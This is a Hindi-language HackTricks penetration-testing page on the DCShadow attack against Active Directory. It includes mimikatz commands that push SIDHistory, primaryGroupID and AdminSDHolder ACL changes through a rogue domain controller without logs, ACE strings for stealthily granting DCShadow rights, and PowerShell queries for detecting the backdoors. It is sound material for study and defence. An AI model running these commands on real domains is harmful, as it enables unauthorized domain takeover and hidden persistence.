# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

यह AD में एक **नया डोमेन कंट्रोलर** पंजीकृत करता है और निर्दिष्ट ऑब्जेक्ट पर **एट्रिब्यूट पुश** करने के लिए इसका उपयोग करता है (SIDHistory, SPNs...) **बिना** **संशोधनों** के बारे में कोई **लॉग** छोड़े। आपको **रूट डोमेन** के भीतर होना चाहिए और आपके पास **DA विशेषाधिकार** होने चाहिए।\
ध्यान दें कि यदि आप गलत डेटा का उपयोग करते हैं, तो काफ़ी भद्दे लॉग दिखाई देंगे।<sup>[[2]](#references)</sup>

हमला करने के लिए आपको mimikatz के 2 इंस्टेंस चाहिए। इनमें से एक SYSTEM विशेषाधिकारों के साथ RPC सर्वर शुरू करेगा (यहाँ आपको वे बदलाव बताने होंगे जिन्हें आप करना चाहते हैं), और दूसरे इंस्टेंस का उपयोग मानों को पुश करने के लिए किया जाएगा:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

ध्यान दें कि **`elevate::token`** , `mimikatz1` सत्र में काम नहीं करेगा, क्योंकि इससे थ्रेड के विशेषाधिकार बढ़ते हैं, जबकि हमें **प्रोसेस के विशेषाधिकार** बढ़ाने हैं।\
आप "LDAP" ऑब्जेक्ट भी चुन सकते हैं: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

आप DA या इन न्यूनतम अनुमतियों वाले उपयोगकर्ता से बदलाव पुश कर सकते हैं:

- **डोमेन ऑब्जेक्ट** पर:
  - _DS-Install-Replica_ (डोमेन में प्रतिकृति जोड़ें/हटाएँ)
  - _DS-Replication-Manage-Topology_ (प्रतिकृति टोपोलॉजी प्रबंधित करें)
  - _DS-Replication-Synchronize_ (प्रतिकृति सिंक्रनाइज़ेशन)
- **कॉन्फ़िगरेशन कंटेनर** में **साइट्स ऑब्जेक्ट** (और उसके चाइल्ड) पर:
  - _CreateChild और DeleteChild_
- **उस कंप्यूटर के ऑब्जेक्ट** पर, जो DC के रूप में पंजीकृत है:
  - _WriteProperty_ (Write नहीं)
- **टार्गेट ऑब्जेक्ट** पर:
  - _WriteProperty_ (Write नहीं)

किसी गैर-विशेषाधिकार प्राप्त उपयोगकर्ता को ये विशेषाधिकार देने के लिए आप [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) का उपयोग कर सकते हैं (ध्यान दें कि इससे कुछ लॉग बनेंगे)। DA विशेषाधिकार होने की तुलना में यह कहीं अधिक प्रतिबंधात्मक है।\
उदाहरण के लिए: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` इसका मतलब है कि उपयोगकर्ता नाम _**student1**_ , मशीन _**mcorp-student1**_ पर लॉग ऑन होने पर, ऑब्जेक्ट _**root1user**_ पर DCShadow अनुमतियाँ रखता है।

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>बैकडोर बनाने के लिए DCShadow का उपयोग

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>प्राथमिक समूह का दुरुपयोग, गणना में कमियाँ और पहचान

- `primaryGroupID` समूह की `member` सूची से अलग एक विशेषता है। DCShadow/DSInternals इसे सीधे लिख सकते हैं (उदाहरण के लिए, **Domain Admins** के लिए `primaryGroupID=512` सेट करना), बिना मशीन पर LSASS द्वारा लागू की जाने वाली पाबंदियों के; लेकिन AD फिर भी उपयोगकर्ता को **स्थानांतरित** करता है: PGID बदलने पर पिछले प्राथमिक समूह की सदस्यता हमेशा हट जाती है (यही व्यवहार किसी भी लक्षित समूह के लिए है), इसलिए आप पुराने प्राथमिक-समूह की सदस्यता बनाए नहीं रख सकते।<sup>[[1]](#references)</sup>
- डिफ़ॉल्ट टूल किसी उपयोगकर्ता को उसके मौजूदा प्राथमिक समूह से हटाने की अनुमति नहीं देते (`ADUC`, `Remove-ADGroupMember`), इसलिए PGID बदलने के लिए आम तौर पर सीधे डायरेक्टरी में बदलाव करने पड़ते हैं (DCShadow/`Set-ADDBPrimaryGroup`)।
- सदस्यता की रिपोर्टिंग में एकरूपता नहीं है:
  - **शामिल करते हैं** प्राथमिक-समूह से प्राप्त सदस्यों को: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center।
  - **शामिल नहीं करते** प्राथमिक-समूह से प्राप्त सदस्यों को: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit में `member` की जाँच, `Get-ADUser <user> -Properties memberOf`।
- यदि **प्राथमिक समूह स्वयं नेस्टेड हो** (उदाहरण के लिए, उपयोगकर्ता का PGID, Domain Admins के भीतर किसी नेस्टेड समूह की ओर संकेत करता हो), तो रिकर्सिव जाँचें प्राथमिक-समूह के सदस्यों को छोड़ सकती हैं; `Get-ADGroupMember -Recursive` या LDAP के रिकर्सिव फ़िल्टर उस उपयोगकर्ता को तब तक नहीं लौटाएँगे, जब तक रिकर्शन में प्राथमिक समूहों का स्पष्ट रूप से समाधान न किया जाए।
- DACL युक्तियाँ: हमलावर उपयोगकर्ता पर `primaryGroupID` के लिए (या गैर-AdminSDHolder समूहों के `member` एट्रिब्यूट पर) **ReadProperty को अस्वीकार** कर सकते हैं, जिससे अधिकांश PowerShell क्वेरी से प्रभावी सदस्यता छिप जाती है; `net group` फिर भी सदस्यता का पता लगा लेगा। AdminSDHolder-संरक्षित समूह ऐसे अस्वीकार नियमों को रीसेट कर देंगे।

पता लगाने/निगरानी के उदाहरण:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

विशेषाधिकार प्राप्त समूहों की तुलना, `Get-ADGroupMember` के आउटपुट को `Get-ADGroup -Properties member` या ADSI Edit से करके करें, ताकि `primaryGroupID` या छिपे हुए एट्रिब्यूट के कारण आई विसंगतियों का पता चल सके।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - DCShadow का उपयोग करके DCShadow अनुमतियाँ देना (बदली हुई अनुमतियों के लॉग के बिना)

हमें अपने उपयोगकर्ता के SID के साथ निम्नलिखित ACEs को अंत में जोड़ना होगा:<sup>[[2]](#references)</sup>

- डोमेन ऑब्जेक्ट पर:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- हमलावर के कंप्यूटर ऑब्जेक्ट पर: `(A;;WP;;;UserSID)`
- लक्षित उपयोगकर्ता ऑब्जेक्ट पर: `(A;;WP;;;UserSID)`
- Configuration कंटेनर में Sites ऑब्जेक्ट पर: `(A;CI;CCDC;;;UserSID)`

किसी ऑब्जेक्ट का मौजूदा ACE प्राप्त करने के लिए: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

इस मामले में आपको केवल एक नहीं, बल्कि **कई बदलाव** करने होंगे। **mimikatz1 सेशन** (RPC सर्वर) में, हर बदलाव के साथ **`/stack` पैरामीटर का उपयोग करें**। इसके बाद, rogue server से सभी स्टैक किए गए बदलाव लागू करने के लिए आपको केवल एक बार **`/push`** करना होगा।

[**ired.team पर DCShadow के बारे में अधिक जानकारी।**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [TrustedSec - प्राथमिक समूह के व्यवहार, रिपोर्टिंग और शोषण के बारे में अनुभव](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [ired.team पर DCShadow का विवरण](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
